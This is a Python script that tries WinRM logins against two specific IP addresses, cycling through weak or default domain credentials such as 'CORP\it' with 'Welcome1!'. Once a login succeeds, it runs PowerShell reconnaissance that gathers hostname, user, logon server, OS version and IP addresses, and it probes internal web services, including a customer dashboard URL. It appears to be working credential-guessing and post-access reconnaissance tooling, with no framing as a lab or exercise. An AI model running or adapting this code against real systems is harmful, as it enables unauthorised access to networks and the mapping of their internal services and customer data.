import traceback
from pypsrp.client import Client

PS = r"""
'HOSTNAME=' + (hostname)
'WHOAMI=' + (whoami)
'LOGONSERVER=' + $env:LOGONSERVER
'OSVER=' + (Get-CimInstance Win32_OperatingSystem).Version
'IPV4=' + ((ipconfig | Select-String 'IPv4') -join ';')
foreach ($u in @('http://localhost:8005/','http://10.165.64.213:8005/','http://localhost:8005/?wsdl')) { try { $r=Invoke-WebRequest -UseBasicParsing -TimeoutSec 8 $u; 'BOX ' + $u + ' => ' + [int]$r.StatusCode + ' len=' + ([string]$r.Content).Length + ' head=' + ([string]$r.Content).Substring(0,[Math]::Min(120,([string]$r.Content).Length)) } catch { 'BOX ' + $u + ' ERR=' + $_.Exception.Message } }
try { $r=Invoke-WebRequest -UseBasicParsing -TimeoutSec 8 -Headers @{'Host'='customermanagement.boats.corp.local'} 'http://169.50.226.145/CustomerDashboard/Index?custId=339335'; 'BOX145H => ' + [int]$r.StatusCode + ' len=' + ([string]$r.Content).Length } catch { 'BOX145H ERR=' + $_.Exception.Message }
try { $r=Invoke-WebRequest -UseBasicParsing -SkipCertificateCheck -TimeoutSec 8 -Headers @{'Host'='customermanagement.boats.corp.local'} 'https://169.50.226.145/CustomerDashboard/Index?custId=339335'; 'BOX145S => ' + [int]$r.StatusCode + ' len=' + ([string]$r.Content).Length } catch { 'BOX145S ERR=' + $_.Exception.Message }
try { $r=Invoke-WebRequest -UseBasicParsing -SkipCertificateCheck -TimeoutSec 8 'https://169.50.226.146/'; 'BOX146S => ' + [int]$r.StatusCode + ' len=' + ([string]$r.Content).Length + ' srv=' + $r.Headers['Server'] } catch { 'BOX146S ERR=' + $_.Exception.Message }
"""

ATTEMPTS = [
    ("169.50.226.146", "CORP\\it", "Welcome1!", 5985, False, "ntlm"),
    ("169.50.226.146", "CORP\\it", "Welcome1!", 5985, True, "ntlm"),
    ("169.50.226.146", "CORP\\it", "Welcome1!", 5985, False, "negotiate"),
    ("169.50.226.146", "CORP\\support", "Welcome1!", 5985, False, "ntlm"),
    ("169.50.226.145", "CORP\\it", "Welcome1!", 5985, False, "ntlm"),
    ("169.50.226.146", "CORP\\zzq-7f9k2x", "bad", 5985, False, "ntlm"),
]

lines = []
for host, u, p, port, ssl, auth in ATTEMPTS:
    try:
        c = Client(host, username=u, password=p, ssl=ssl, port=port, path='wsman',
                   auth=auth, encryption='auto', cert_validation=False,
                   operation_timeout=60, read_timeout=60, connection_timeout=15)
        o, e, rc = c.execute_ps(PS)
        lines.append("== TRY %s %s ssl=%s auth=%s OK rc=%s" % (host, u, ssl, auth, rc))
        lines.append("--STDOUT--"); lines.append(str(o))
        lines.append("--STDERR-- %s" % str(e)[:300])
        break
    except Exception as ex:
        lines.append("== TRY %s %s ssl=%s auth=%s FAIL %s %s" % (host, u, ssl, auth, type(ex).__name__, str(ex)[:200]))
open("out_ps.txt", "w").write("\n".join(lines) + "\n")
print("\n".join(lines))
